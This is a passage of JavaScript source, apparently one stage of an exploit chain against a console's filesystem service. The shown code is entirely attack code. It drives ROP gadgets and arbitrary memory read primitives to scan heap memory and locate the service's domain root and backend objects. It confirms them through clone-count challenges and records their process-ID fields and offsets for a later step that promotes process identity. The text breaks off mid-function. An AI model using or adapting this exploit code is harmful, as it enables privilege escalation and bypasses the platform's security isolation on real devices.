import coreRuntime from "../runtime.mjs";
import {isVerboseLogging, verboseLog} from "../logger.mjs";
import {hasByteDifferentFast, isSafeCacheTailOrCleanEntries, readFsAddressBytes} from "./util.mjs";

const {
    AnalysisBytes,
    GADGET_MEMSET,
    RootLayout,
    allocPage,
    call_rop,
    cloneObject,
    closeHandle,
    hex32,
    ipcStorageRead,
    openDomainSession,
    read32,
    read64,
    read8,
    write64
} = coreRuntime;

// ----- Root identity inspection -----

/**
 * S19, read side: walk the address plan to the fsp-srv domain root and its two
 * backend objects, then prove who they are with clone-count and stability
 * challenges. Nothing gets written; the caller decides what to promote.
 *
 * Returns the domain session, the identity snapshots the promotion step needs, and
 * whether another candidate could still qualify.
 */
export async function inspectFspIdentityTargetsReadOnly(input) {
    const config = input.config;
    const optimizeRootCandidateScan = input.optimizeRootCandidateScan === true;
    const collectRootScanTiming = input.collectRootScanTiming === true;
    const addressPlan = input.addressPlan;
    const candidateHandle = input.candidateHandle;
    let domainSession = input.domainSession;
    let rootCandidateRetryable = input.rootCandidateRetryable;
    let rootPidRead = input.rootPidRead;
    let verifiedIdentityTargets = input.verifiedIdentityTargets;
    const addressReadInput = {config, addressPlan, candidateHandle};
    let retainedCacheLayout = null;
    var retainedArrays = [];
    var retainedOwners = [];
    var retainedArrayRejects = [];
    var retainedArraySeen = Object.create(null);
    var retainedOwnerSeen = Object.create(null);
    var retainedHeader0 = AnalysisBytes.readU64LE(addressPlan.bytes, 0);
    var retainedHeader1 = AnalysisBytes.readU64LE(addressPlan.bytes, 8);
    var retainedHeader0Low = Number(retainedHeader0 & 0xFFFFFFFFn);
    var retainedHeader0High = Number(retainedHeader0 >> 32n);
    var retainedHeader1Low = Number(retainedHeader1 & 0xFFFFFFFFn);
    var retainedHeader1High = Number(retainedHeader1 >> 32n);
    var retainedStorageLow = Number(addressPlan.storageSize) >>> 0;
    var retainedStorageHigh = Math.floor(Number(addressPlan.storageSize) / 0x100000000);
    var rootTiming = {startedAt: collectRootScanTiming ? Date.now() : 0,
        clearMs: 0, readMs: 0, tailMs: 0, viewMs: 0,
        scanMs: 0, chunksRead: 0, wordReads: 0,
        capturePath: "read64"};


    function rememberRetainedArray(address, bytes, offset) {
        if (isRetainedArrayRecord(bytes, offset)) {
            if (retainedArrayRejects.length < 2) {
                retainedArrayRejects.push({address: address,
                    tail: bytes.slice(offset + 0x30, offset + 0x30 + 0x60)});
            }

            return;
        }

        var key = address.toString(16);

        if (retainedArraySeen[key]) {
            return;
        }

        retainedArraySeen[key] = true;
        retainedArrays.push({address, bytes: bytes.slice(offset, offset + 0x5A0)});
    }

    function rememberRetainedOwner(address, bytes, offset) {
        if (isRetainedOwnerRecord(bytes, offset)) {
            return;
        }

        var array = AnalysisBytes.readU64LE(bytes, offset + 0x48);

        if (array < 0x100000000n || array >= 0x8000000000n ||
            array % 8n !== 0n) {
            return;
        }

        var key = address.toString(16);

        if (retainedOwnerSeen[key]) {
            return;
        }

        retainedOwnerSeen[key] = true;
        retainedOwners.push({address, array: Number(array),
            bytes: bytes.slice(offset, offset + 0x78)});
    }

    /*
     * The array scan pre-filters on the plan header, before any other guard, so an array
     * that fails that test never reaches the tail check and leaves no trace in the log.
     * Name the fields that deviate: `+0x20` and `+0x28` carry the block pointer and its
     * capacity, which is exactly what a primed descriptor sets and what the pre-filter
     * demands to be zero.
     */
    function formatRetainedArrayHeaderFaults(bytes) {
        var faults = [];

        if (AnalysisBytes.readU64LE(bytes, 0) !== retainedHeader0) {
            faults.push("+0x00=" + AnalysisBytes.readU64LE(bytes, 0).toString(16));
        }

        if (AnalysisBytes.readU64LE(bytes, 8) !== retainedHeader1) {
            faults.push("+0x08=" + AnalysisBytes.readU64LE(bytes, 8).toString(16));
        }

        if (bytes[0x10] !== 0) {
            faults.push("+0x10=" + bytes[0x10]);
        }

        if (AnalysisBytes.readU64LE(bytes, 0x18) !== 0n) {
            faults.push("+0x18=" + AnalysisBytes.readU64LE(bytes, 0x18).toString(16));
        }

        if (AnalysisBytes.readU64LE(bytes, 0x20) !== 0n) {
            faults.push("+0x20=" + AnalysisBytes.readU64LE(bytes, 0x20).toString(16));
        }

        if (AnalysisBytes.readU64LE(bytes, 0x28) !== 0n) {
            faults.push("+0x28=" + AnalysisBytes.readU64LE(bytes, 0x28).toString(16));
        }

        return faults.length ? faults.join(",") : "accepts";
    }

    function hasPairedRetainedArray() {
        for (var pairOwnerIndex = 0; pairOwnerIndex < retainedOwners.length;
            pairOwnerIndex++) {
            for (var pairArrayIndex = 0; pairArrayIndex < retainedArrays.length;
                pairArrayIndex++) {
                if (retainedOwners[pairOwnerIndex].array ===
                    retainedArrays[pairArrayIndex].address) {
                    return true;
                }
            }
        }

        return false;
    }

    function copyNativeBytes(pointer, length) {
        var bytes = new Array(length);

        if (!optimizeRootCandidateScan) {
            for (var i = 0; i < length; i++) {
                bytes[i] = Number(read8(pointer + BigInt(i)));
            }
            return bytes;
        }

        var wordEnd = length - length % 8;
        for (var wordOffset = 0; wordOffset < wordEnd; wordOffset += 8) {
            var word = read64(pointer + BigInt(wordOffset));
            for (var byteIndex = 0; byteIndex < 8; byteIndex++) {
                bytes[wordOffset + byteIndex] = Number(word & 0xFFn);
                word >>= 8n;
            }
        }
        for (var tailOffset = wordEnd; tailOffset < length; tailOffset++) {
            bytes[tailOffset] = Number(read8(pointer + BigInt(tailOffset)));
        }
        return bytes;
    }


    function scanRetainedNativeChunk(buffer, chunkAddress, scanArrays) {
        var chunkLength = config.ROOT_CAPTURE_CHUNK;

        if (scanArrays) {
            for (var offset = 0; offset + 0x5A0 <= chunkLength; offset += 8) {
                if (hasInvalidNativeRetainedArrayHeader(buffer, offset)) {
                    continue;
                }

                var tail = copyNativeBytes(buffer + BigInt(offset + 0x30), 0x570);
                // Reuse the reference tail-shape guard exactly, on a compact local view.
                var candidate = new Array(0x5A0);
                for (var ti = 0; ti < tail.length; ti++) {
                    candidate[0x30 + ti] = tail[ti];
                }

                if (!isSafeCacheTailOrCleanEntries(candidate, 0x30,
                                                   Number(addressPlan.storageSize))) {
                    continue;
                }

                rememberRetainedArray(chunkAddress + offset, [
                    ...copyNativeBytes(buffer + BigInt(offset), 0x30), ...tail
                ], 0);
            }
        }

        for (var ownerOffset = 0; ownerOffset + 0x78 <= chunkLength;
            ownerOffset += 8) {
            if (hasInvalidNativeRetainedOwnerHeader(buffer, ownerOffset)) {
                continue;
            }

            var ownerBytes = copyNativeBytes(buffer + BigInt(ownerOffset), 0x78);
            rememberRetainedOwner(chunkAddress + ownerOffset,
                                  ownerBytes, 0);
        }
    }

    function scanRetainedBoundary(previousTail, previousStart, headBytes) {
        if (!previousTail || previousTail.length !== 0x5A0 ||
            !headBytes || headBytes.length !== 0x5A0) {
            return;
        }

        var boundary = previousTail.concat(headBytes);
        for (var offset = 0; offset < 0x5A0; offset += 8) {
            rememberRetainedArray(previousStart + offset, boundary, offset);
        }
        var ownerStart = 0x5A0 - 0x78;
        for (var ownerOffset = ownerStart; ownerOffset < 0x5A0;
            ownerOffset += 8) {
            rememberRetainedOwner(previousStart + ownerOffset, boundary,
                                  ownerOffset);
        }
    }

    const lookupResult = (ok) => ({ok,
        domainSession: ok ? domainSession : null,
        rootCandidateRetryable, rootPidRead,
        verifiedIdentityTargets: ok ? verifiedIdentityTargets : null,
        rootTiming: collectRootScanTiming ? {
            clearMs: rootTiming.clearMs,
            readMs: rootTiming.readMs,
            tailMs: rootTiming.tailMs,
            viewMs: rootTiming.viewMs,
            scanMs: rootTiming.scanMs,
            capturePath: rootTiming.capturePath,
            lookupMs: Math.max(0, Date.now() - rootTiming.startedAt -
                rootTiming.clearMs - rootTiming.readMs - rootTiming.scanMs),
            chunksRead: rootTiming.chunksRead,
            wordReads: rootTiming.wordReads
        } : null});
    rootCandidateRetryable = false;
    var opened = openDomainSession();

    if (!opened) {
        return lookupResult(false);
    }

    domainSession = opened;
    var cloneHandles = [];
    var chunkView = null;
    var verified = false;

    try {
        var domainId = Number(opened.rootObj) >>> 0;

        if (domainId === 0 || domainId > 0x4000) {
            return lookupResult(false);
        }

        var anchor = Number(addressPlan.target);
        var captureStart = anchor - config.ROOT_CAPTURE_BACK;
        var captureEnd = captureStart + config.ROOT_CAPTURE_SIZE;
        var lowerStart = Number(addressPlan.lowerWindow.proposedStart);
        var startOffset = captureStart - Number(addressPlan.addressBias);
        var periodRemainder = Number(addressPlan.readOffset) % config.ROOT_CAPTURE_CHUNK;

        if (isInvalidRootCaptureRange(anchor, captureStart, captureEnd,
                                      lowerStart, startOffset, periodRemainder, addressPlan, config)) {
            return lookupResult(false);
        }


        var captureBuf = allocPage(config.ROOT_CAPTURE_CHUNK + 0x2000);

        if (!captureBuf) {
            return lookupResult(false);
        }

        /*
         * Every chunk is read into the same buffer, so one view serves the whole
         * capture. It is null whenever the core exposes no `addrof` or the self-test
         * refuses, and the scan then keeps the read64 path.
         */
        chunkView = optimizeRootCandidateScan
            ? openChunkView(captureBuf, config.ROOT_CAPTURE_CHUNK) : null;

        if (collectRootScanTiming) {
            /*
             * "view+bytes" says the boundary pass could read its bytes through the view.
             * A plain "view" means V8 kept a pointer per view, so only the word loop uses
             * it and the tail keeps the read64 cost, which is worth knowing before
             * blaming a missing gain on the wrong change.
             */
            if (!chunkView) {
                rootTiming.capturePath = "read64";
            } else if (chunkView.bytes) {
                rootTiming.capturePath = "view+bytes";
            } else {
                rootTiming.capturePath = "view";
            }
        }

        var domainCandidates = [];
        var domainCandidateSeen = {};
        var carry = null;
        var retainedBoundaryTail = null;
        var retainedBoundaryAddress = 0;
        var captureChunksDone = 0;

        for (var chunkIndex = 0; chunkIndex < config.ROOT_CAPTURE_CHUNKS;
            chunkIndex++) {
            var chunkOffset = startOffset + chunkIndex * config.ROOT_CAPTURE_CHUNK;
            var chunkAddress = captureStart + chunkIndex * config.ROOT_CAPTURE_CHUNK;
            var bucketStart = Math.floor(chunkOffset / config.CONTROL_SIZE) *
                config.CONTROL_SIZE;

            if (bucketStart % config.ROOT_CAPTURE_CHUNK !== 0 ||
                chunkOffset % config.ROOT_CAPTURE_CHUNK !== periodRemainder ||
                chunkOffset + config.ROOT_CAPTURE_CHUNK > addressPlan.storageSize) {
                return lookupResult(false);
            }

            var clearStartedAt = collectRootScanTiming ? Date.now() : 0;
            call_rop(GADGET_MEMSET, captureBuf, 0xA5n,
                     BigInt(config.ROOT_CAPTURE_CHUNK));

            if (collectRootScanTiming) {
                rootTiming.clearMs += Date.now() - clearStartedAt;
            }

            var readStartedAt = collectRootScanTiming ? Date.now() : 0;
            var captureReply = ipcStorageRead(candidateHandle, chunkOffset,
                                              config.ROOT_CAPTURE_CHUNK, captureBuf);

            if (collectRootScanTiming) {
                rootTiming.readMs += Date.now() - readStartedAt;
            }

            if (captureReply.error !== 0) {
                return lookupResult(false);
            }

            if (collectRootScanTiming) {
                rootTiming.chunksRead++;
            }

            var scanStartedAt = collectRootScanTiming ? Date.now() : 0;

            if (!hasByteDifferentFast(captureBuf,
                                      config.ROOT_CAPTURE_CHUNK, 0xA5)) {
                if (collectRootScanTiming) {
                    rootTiming.scanMs += Date.now() - scanStartedAt;
                }

                return lookupResult(false);
            }

            var tailStartedAt = collectRootScanTiming ? Date.now() : 0;
            var boundaryHead;

            if (chunkView && chunkView.bytes) {
                boundaryHead = toByteArray(chunkView.bytes, 0, 0x5A0);
            } else {
                boundaryHead = copyNativeBytes(captureBuf, 0x5A0);
            }

            scanRetainedBoundary(retainedBoundaryTail,
                                 retainedBoundaryAddress, boundaryHead);

            if (!optimizeRootCandidateScan) {
                scanRetainedNativeChunk(captureBuf, chunkAddress, true);
            }

            if (chunkView && chunkView.bytes) {
                retainedBoundaryTail = toByteArray(chunkView.bytes,
                                                   config.ROOT_CAPTURE_CHUNK - 0x5A0, 0x5A0);
            } else {
                retainedBoundaryTail = copyNativeBytes(captureBuf +
                    BigInt(config.ROOT_CAPTURE_CHUNK - 0x5A0), 0x5A0);
            }

            retainedBoundaryAddress = chunkAddress +
                config.ROOT_CAPTURE_CHUNK - 0x5A0;

            if (collectRootScanTiming) {
                rootTiming.tailMs += Date.now() - tailStartedAt;
            }

            var scanInput = {buffer: captureBuf,
                chunkAddress, carry, candidates: domainCandidates,
                seen: domainCandidateSeen, config,
                scanRetainedArrays: optimizeRootCandidateScan,
                retainedOwnerSize: BigInt(addressPlan.storageSize),
                retainedHeader0, retainedHeader1,
                rememberRetainedArray, rememberRetainedOwner,
                copyNativeBytes};
            var scannedChunk;
            var viewStartedAt = collectRootScanTiming ? Date.now() : 0;

            if (!optimizeRootCandidateScan) {
                scannedChunk = scanRootDomainChunk(scanInput);
            } else if (chunkView) {
                scanInput.words = chunkView.words;
                scannedChunk = scanRootDomainChunkFromView(scanInput);
            } else {
                scannedChunk = scanRootDomainChunkPrefiltered(scanInput);
            }

            if (collectRootScanTiming) {
                rootTiming.viewMs += Date.now() - viewStartedAt;
            }

            domainCandidates = scannedChunk.candidates;
            domainCandidateSeen = scannedChunk.seen;

            if (collectRootScanTiming) {
                rootTiming.wordReads += scannedChunk.reads || 0;
            }

            carry = captureDomainTail({buffer: captureBuf, chunkAddress,
                config, copyNativeBytes});
            captureChunksDone++;

            if (collectRootScanTiming) {
                rootTiming.scanMs += Date.now() - scanStartedAt;
            }

            var progressChunk = Math.ceil(config.ROOT_CAPTURE_CHUNKS / 2);

            if (captureChunksDone === progressChunk &&
                typeof input.reportProgress === "function") {
                await input.reportProgress("FSP root capture and scan in progress: " +
                    captureChunksDone + "/" + config.ROOT_CAPTURE_CHUNKS + " chunks; wrappers=" + domainCandidates.length +
                    "; cache arrays/owners=" + retainedArrays.length + "/" +
                    retainedOwners.length + ".");
            }
        }

        /*
         * The pattern scan above only accepts an array whose slot 0 still matches the plan,
         * and the copy rewrites exactly that key, so an alias can land while no candidate
         * array is found at all. Owners carry their array address at `+0x48`, so when the
         * pattern scan produced nothing that pairs, read the owners' arrays directly.
         *
         * The recovery stays a fallback on purpose: a healthy run already finds exactly one
         * pair, and adding candidates could turn that pair into two and lose it. Every
         * rejection is named, because whether the tail guard accepts a written slot is the
         * open question this loop exists to answer.
         */
        if (!hasPairedRetainedArray()) {
            for (var ownerArrayIndex = 0; ownerArrayIndex < retainedOwners.length;
                ownerArrayIndex++) {
                var ownerArrayAddress = retainedOwners[ownerArrayIndex].array;
                var ownerArrayKey = ownerArrayAddress.toString(16);
                var ownerArrayState = "tail-accepted";

                if (retainedArraySeen[ownerArrayKey]) {
                    continue;
                }

                if (!RootLayout.rangeContains(captureStart, config.ROOT_CAPTURE_SIZE,
                                              ownerArrayAddress, 0x5A0)) {
                    ownerArrayState = "outside-capture";
                } else {
                    var ownerArrayRead = await readFsAddressBytes({...addressReadInput,
                        address: ownerArrayAddress, length: 0x5A0, outputBuf: captureBuf});

                    /*
                     * The guard reads the tail after the 0x30-byte descriptor, same as
                     * isRetainedArrayRecord. Passing 0 would test the alias prefix's flags
                     * byte as a path and reject the only array this fallback targets.
                     */
                    if (!ownerArrayRead.ok) {
                        ownerArrayState = "read-failed";
                    } else if (!isSafeCacheTailOrCleanEntries(ownerArrayRead.bytes, 0x30,
                                                              Number(addressPlan.storageSize))) {
                        ownerArrayState = "tail-rejected";
                    } else {
                        retainedArraySeen[ownerArrayKey] = true;
                        retainedArrays.push({address: ownerArrayAddress,
                            bytes: ownerArrayRead.bytes});
                    }
                }

                if (isVerboseLogging()) {
                    await verboseLog("Root scan: owner-array[0x" + ownerArrayKey +
                        "] " + ownerArrayState + ".");
                }
            }
        }

        var retainedPairs = [];
        for (var retainedOwnerIndex = 0;
            retainedOwnerIndex < retainedOwners.length;
            retainedOwnerIndex++) {
            var retainedOwner = retainedOwners[retainedOwnerIndex];
            for (var retainedArrayIndex = 0;
                retainedArrayIndex < retainedArrays.length;
                retainedArrayIndex++) {
                var retainedArray = retainedArrays[retainedArrayIndex];

                if (retainedOwner.array === retainedArray.address) {
                    retainedPairs.push({array: retainedArray.address,
                        owner: retainedOwner.address,
                        arrayBytes: retainedArray.bytes,
                        ownerBytes: retainedOwner.bytes});
                }
            }
        }
        var retainedPairMap = Object.create(null);
        for (var retainedPairIndex = 0;
            retainedPairIndex < retainedPairs.length;
            retainedPairIndex++) {
            var retainedPair = retainedPairs[retainedPairIndex];
            retainedPairMap[retainedPair.array.toString(16) + ":" +
                retainedPair.owner.toString(16)] = retainedPair;
        }
        var retainedPairKeys = Object.keys(retainedPairMap);

        if (retainedPairKeys.length === 1) {
            retainedCacheLayout = {...retainedPairMap[retainedPairKeys[0]],
                captureStart, captureEnd};
        }

        if (isVerboseLogging()) {
            await verboseLog("Root scan: cache arrays=" + retainedArrays.length +
                " owners=" + retainedOwners.length + " pairs=" + retainedPairKeys.length +
                " · capture=0x" + captureStart.toString(16) + "..0x" +
                captureEnd.toString(16) + " · anchor=0x" + anchor.toString(16) + ".");
        }

        if (retainedArrays.length) {
            if (isVerboseLogging()) {
                await verboseLog("Root scan: array[0]=0x" +
                    retainedArrays[0].address.toString(16) + ".");
            }
        }

        for (var rejectIndex = 0; rejectIndex < retainedArrayRejects.length;
            rejectIndex++) {
            var reject = retainedArrayRejects[rejectIndex];

            if (isVerboseLogging()) {
                await verboseLog("Root scan: array at 0x" + reject.address.toString(16) +
                    " matched the plan header but its tail guard refused it · tail=" +
                    AnalysisBytes.toHex(reject.tail, 0, reject.tail.length) + ".");
            }
        }

        if (isVerboseLogging()) {
            await verboseLog("Root scan: plan key=" +
                AnalysisBytes.toHex(addressPlan.bytes, 0, 0x28) + ".");
        }

        if (!retainedCacheLayout && retainedOwners.length) {
            for (var probeIndex = 0;
                probeIndex < retainedOwners.length && probeIndex < 5;
                probeIndex++) {
                var ownerArray = retainedOwners[probeIndex].array;
                var arrayProbe = await readFsAddressBytes({...addressReadInput,
                    address: ownerArray, length: 0x120, outputBuf: captureBuf});

                if (arrayProbe.ok) {
                    var slotSummary = [];

                    for (var probeSlot = 1; probeSlot < 10; probeSlot++) {
                        var probeOffset = probeSlot * 0x90;
                        var probeEntry = AnalysisBytes.readU64LE(arrayProbe.bytes, probeOffset);
                        var probeSize = AnalysisBytes.readU64LE(arrayProbe.bytes, probeOffset + 8);

                        slotSummary.push(probeSlot + ":" + probeEntry.toString(16) + "/" +
                            probeSize.toString(16) + "/d" +
                            arrayProbe.bytes[probeOffset + 0x11]);
                    }

                    if (isVerboseLogging()) {
                        await verboseLog("Root scan: owner[" + probeIndex +
                            "]=0x" + retainedOwners[probeIndex].address.toString(16) +
                            " array=0x" + ownerArray.toString(16) + " · header=" +
                            AnalysisBytes.toHex(arrayProbe.bytes, 0, 0x30) +
                            " · tail0=" + AnalysisBytes.toHex(arrayProbe.bytes, 0x30, 0x90) +
                            " · slots=" + slotSummary.join(" ") +
                            " · plan-header=" +
                            formatRetainedArrayHeaderFaults(arrayProbe.bytes) + ".");
                    }
                } else {
                    if (isVerboseLogging()) {
                        await verboseLog("Root scan: owner[" + probeIndex +
                            "] array read failed at 0x" + ownerArray.toString(16) +
                            " (" + (arrayProbe.error || "unknown") + ").");
                    }
                }
            }
        }

        var groups = RootLayout.groupDomainCandidates(domainCandidates);

        var tableMatches = [];
        for (var gi = 0; gi < groups.length; gi++) {
            var group = groups[gi];

            if (!RootLayout.rangeContains(captureStart, config.ROOT_CAPTURE_SIZE,
                                          group.manager, 0x20)) {
                continue;
            }

            var managerRead = await readFsAddressBytes({...addressReadInput,
                address: group.manager, length: 0x20, outputBuf: captureBuf});

            if (!managerRead.ok) {
                if (managerRead.fatal) {
                    return lookupResult(false);
                }

                continue;
            }

            var managerCount = AnalysisBytes.readU32LE(managerRead.bytes, 0x10);
            var tablePointer = AnalysisBytes.readU64LE(managerRead.bytes, 0x18);
            var managerCapacityOk = managerCount === 0x4000;
            var tablePointerCanonical = RootLayout.isCanonicalPointer(tablePointer);

            if (!managerCapacityOk || !tablePointerCanonical) {
                continue;
            }

            var table = Number(tablePointer);
            var tableInCapture = RootLayout.rangeContains(captureStart,
                                                          config.ROOT_CAPTURE_SIZE, table, 0x4000);

            if (!tableInCapture) {
                continue;
            }

            var entryIndex = domainId - 1;
            var entryAddress = table + entryIndex * 0x30;
            var entryInCapture = RootLayout.rangeContains(captureStart,
                                                          config.ROOT_CAPTURE_SIZE, entryAddress, 0x30);
            var entryInTable = entryAddress >= table &&
                entryAddress + 0x30 <= table + managerCount * 0x30;

            if (!entryInCapture || !entryInTable) {
                continue;
            }

            var entryRead = await readFsAddressBytes({...addressReadInput,
                address: entryAddress, length: 0x30, outputBuf: captureBuf});

            if (!entryRead.ok) {
                if (entryRead.fatal) {
                    return lookupResult(false);
                }

                continue;
            }

            var entryDomain = AnalysisBytes.readU64LE(entryRead.bytes, 0x18);
            var objectAddress = AnalysisBytes.readU64LE(entryRead.bytes, 0x20);
            var domainCandidate = null;
            for (var di = 0; di < group.domains.length; di++) {
                if (BigInt(group.domains[di].address) === entryDomain) {
                    domainCandidate = group.domains[di];
                    break;
                }
            }
            var domainAddressMatched = !!domainCandidate;
            var objectPointerCanonical = RootLayout.isCanonicalPointer(objectAddress);

            if (!domainAddressMatched || !objectPointerCanonical) {
                continue;
            }

            var wrapperRead = await readFsAddressBytes({...addressReadInput,
                address: domainCandidate.address, length: 0x20,
                outputBuf: captureBuf});

            if (!wrapperRead.ok) {
                if (wrapperRead.fatal) {
                    return lookupResult(false);
                }

                continue;
            }

            var wrapperVptr0 = AnalysisBytes.readU64LE(wrapperRead.bytes, 0);
            var wrapperVptr1 = AnalysisBytes.readU64LE(wrapperRead.bytes, 8);
            var wrapperManager = AnalysisBytes.readU64LE(wrapperRead.bytes, 0x18);
            var expectedWrapperVptr0 = BigInt(group.rootVptr + 0x28e0);
            var expectedWrapperVptr1 = BigInt(group.rootVptr + 0x2938);
            var wrapperVptr0Matched = wrapperVptr0 === expectedWrapperVptr0;
            var wrapperVptr1Matched = wrapperVptr1 === expectedWrapperVptr1;
            var wrapperManagerMatched = wrapperManager === BigInt(group.manager);

            if (!wrapperVptr0Matched || !wrapperVptr1Matched ||
                !wrapperManagerMatched) {
                continue;
            }

            tableMatches.push({domainId: domainId, entry: entryAddress,
                domain: domainCandidate.address, object: Number(objectAddress),
                manager: group.manager, table: table,
                rootVptr: group.rootVptr, entryBytes: entryRead.bytes});
        }

        if (tableMatches.length !== 1) {

            /*
             * The address read itself was valid, but this capture found no table
             * entry for the session's domain id. A later bounded candidate capture
             * may still cover the right heap region.
             */
            rootCandidateRetryable = true;
            return lookupResult(false);
        }

        var located = tableMatches[0];

        var rootRead = await readFsAddressBytes({...addressReadInput,
            address: located.object, length: 0x40, outputBuf: captureBuf});

        if (!rootRead.ok) {
            if (!rootRead.fatal) {
                rootCandidateRetryable = true;
            }

            return lookupResult(false);
        }

        var rootBytes = rootRead.bytes;
        var rootObjectVptr = AnalysisBytes.readU64LE(rootBytes, 0);
        var rootRefCount = AnalysisBytes.readU32LE(rootBytes, 0x38);

        if (rootObjectVptr !== BigInt(located.rootVptr) ||
            rootRefCount === 0 || rootRefCount >= 0x1000000) {
            rootCandidateRetryable = true;
            return lookupResult(false);
        }

        var liveBaseline = rootBytes.slice();
        var expectedCount = rootRefCount + 3;
        var cloneOpened = true;
        var challengeOnlyCounter = false;
        var challengeRestored = false;
        var cloneCloseOk = true;

        if (expectedCount > 0xFFFFFFFF) {
            cloneOpened = false;
        }

        try {
            if (cloneOpened) {
                for (var cloneIndex = 0; cloneIndex < 3; cloneIndex++) {
                    var cloneHandle = cloneObject(opened.handle, domainId);

                    if (!cloneHandle) {
                        cloneOpened = false;
                        break;
                    }

                    cloneHandles.push(cloneHandle);
                }
            }

            if (cloneOpened && cloneHandles.length === 3) {
                var duringRead = await readFsAddressBytes({...addressReadInput,
                    address: located.object, length: 0x40,
                    outputBuf: captureBuf});

                if (duringRead.ok) {
                    var expectedDuring = liveBaseline.slice();
                    AnalysisBytes.writeU32LE(expectedDuring, 0x38, expectedCount);
                    challengeOnlyCounter = AnalysisBytes.equal(duringRead.bytes,
                                                               expectedDuring);
                }
            }
        } finally {
            var failedCloneCloses = [];
            var stillOpenClones = [];
            for (var closeIndex = cloneHandles.length - 1;
                closeIndex >= 0; closeIndex--) {
                var challengedHandle = cloneHandles[closeIndex];
                var closeResult = Number(closeHandle(challengedHandle)) >>> 0;

                if (closeResult !== 0) {
                    cloneCloseOk = false;
                    failedCloneCloses.push(hex32(closeResult));
                    stillOpenClones.push(challengedHandle);
                }
            }
            cloneHandles = stillOpenClones;
        }

        var restoredRead = await readFsAddressBytes({...addressReadInput,
            address: located.object, length: 0x40, outputBuf: captureBuf});

        if (restoredRead.ok) {
            challengeRestored = AnalysisBytes.equal(restoredRead.bytes,
                                                    liveBaseline);
        }

        if (!challengeRestored || !cloneCloseOk) {
            return lookupResult(false);
        }

        if (!challengeOnlyCounter) {
            rootCandidateRetryable = true;
            return lookupResult(false);
        }

        var rootPid = AnalysisBytes.readU64LE(liveBaseline, 0x30);
        rootPidRead = true;
        var rootPidPlausible = rootPid > 1n && rootPid < 0x1000000n;

        if (!rootPidPlausible) {
            return lookupResult(false);
        }

        var backendChecksOk = true;
        var backendResults = [];
        var ncaRaw = AnalysisBytes.readU64LE(rootBytes, 0x10);
        var ncaControl = AnalysisBytes.readU64LE(rootBytes, 0x18);
        var saveRaw = AnalysisBytes.readU64LE(rootBytes, 0x20);
        var saveControl = AnalysisBytes.readU64LE(rootBytes, 0x28);
        backendResults.push(await inspectRootBackend("nca", ncaRaw,
                                                     ncaControl, 0x20, rootPid, captureBuf, addressReadInput));
        backendResults.push(await inspectRootBackend("save", saveRaw,
                                                     saveControl, 0x28, rootPid, captureBuf, addressReadInput));
        for (var backendIndex = 0; backendIndex < backendResults.length;
            backendIndex++) {
            var backendResult = backendResults[backendIndex];

            if (hasInvalidRootBackendResult(backendResult)) {
                backendChecksOk = false;
            }
        }

        var rootFinalRead = await readFsAddressBytes({...addressReadInput,
            address: located.object, length: 0x40, outputBuf: captureBuf});
        var rootStable = rootFinalRead.ok &&
            AnalysisBytes.equal(rootFinalRead.bytes, liveBaseline);

        verified = rootPidPlausible && challengeOnlyCounter &&
            challengeRestored && cloneCloseOk && rootStable &&
            backendResults.length === 2 && backendChecksOk;

        if (verified) {
            verifiedIdentityTargets = {
                domainId: domainId,
                retainedCache: retainedCacheLayout,
                retainedCounts: {arrays: retainedArrays.length,
                    owners: retainedOwners.length, pairs: retainedPairKeys.length},
                domainLayout: {
                    domainId: located.domainId,
                    entry: located.entry,
                    domain: located.domain,
                    object: located.object,
                    manager: located.manager,
                    table: located.table,
                    rootVptr: located.rootVptr,
                    entryBytes: Array.from(located.entryBytes),
                    captureStart: captureStart,
                    captureEnd: captureEnd
                },
                fields: [
                    {name: "root", object: Number(located.object),
                        objectSize: 0x40, pidOffset: 0x30,
                        before: rootPid, beforeBytes: liveBaseline.slice()},
                    {name: "nca", object: backendResults[0].address,
                        objectSize: 0x60, pidOffset: 0x20,
                        before: backendResults[0].pid,
                        beforeBytes: backendResults[0].bytes.slice()},
                    {name: "save", object: backendResults[1].address,
                        objectSize: 0x60, pidOffset: 0x28,
                        before: backendResults[1].pid,
                        beforeBytes: backendResults[1].bytes.slice()}
                ]
            };
        }

        return lookupResult(verified);
    } finally {
        closeChunkView(chunkView);

        if (cloneHandles.length) {
            for (var leftIndex = cloneHandles.length - 1;
                leftIndex >= 0; leftIndex--) {
                closeHandle(cloneHandles[leftIndex]);
            }
            cloneHandles = [];
        }

        if (domainSession && !verified) {
            closeHandle(domainSession.handle);
            domainSession = null;
        }
    }

    function hasInvalidRootBackendResult(result) {
        return !result.read || !result.linksOk || !result.vptrShapeOk ||
            !result.pidOk || !result.stable;
    }

    function isInvalidRootCaptureRange(anchor, captureStart, captureEnd,
                                       lowerStart, startOffset, periodRemainder, addressPlan, config) {
        return !Number.isSafeInteger(anchor) ||
            !Number.isSafeInteger(captureStart) ||
            captureStart < 0x100000000 ||
            captureEnd !== anchor - config.ROOT_CAPTURE_GAP ||
            !addressPlan.lowerWindow ||
            addressPlan.lowerWindow.prefix < config.ROOT_CAPTURE_BACK ||
            captureStart < lowerStart || captureEnd > anchor || startOffset < 0 ||
            startOffset % config.ROOT_CAPTURE_CHUNK !== periodRemainder ||
            Math.floor(startOffset / config.CONTROL_SIZE) *
                config.CONTROL_SIZE % config.ROOT_CAPTURE_CHUNK !== 0 ||
            startOffset + config.ROOT_CAPTURE_SIZE > addressPlan.storageSize ||
            config.ROOT_CAPTURE_CHUNKS !== 31;
    }

    /*
     * The boundary pass asks these two questions 195 times per chunk, on byte arrays.
     * A qword comparison through readU64LE rebuilds a BigInt in eight shift-and-or steps,
     * which made the pass cost 9.7 ms per chunk. Comparing the two 32-bit halves asks the
     * same question with plain integers: the pair (low, high) is the qword, so equality of
     * both halves is equality of the qword, with no BigInt anywhere.
     */
    function isRetainedArrayRecord(bytes, offset) {
        if (offset < 0 || offset + 0x5A0 > bytes.length) {
            return true;
        }

        if (!isWordEqual(bytes, offset, retainedHeader0Low, retainedHeader0High) ||
            !isWordEqual(bytes, offset + 8, retainedHeader1Low, retainedHeader1High) ||
            bytes[offset + 0x10] !== 0) {
            return true;
        }

        if (!isZeroWord(bytes, offset + 0x18) ||
            !isZeroWord(bytes, offset + 0x20) ||
            !isZeroWord(bytes, offset + 0x28)) {
            return true;
        }

        return !isSafeCacheTailOrCleanEntries(bytes, offset + 0x30,
                                              Number(addressPlan.storageSize));
    }

    function isRetainedOwnerRecord(bytes, offset) {
        if (offset < 0 || offset + 0x78 > bytes.length) {
            return true;
        }

        if (!isWordEqual(bytes, offset + 0x20, retainedStorageLow, retainedStorageHigh) ||
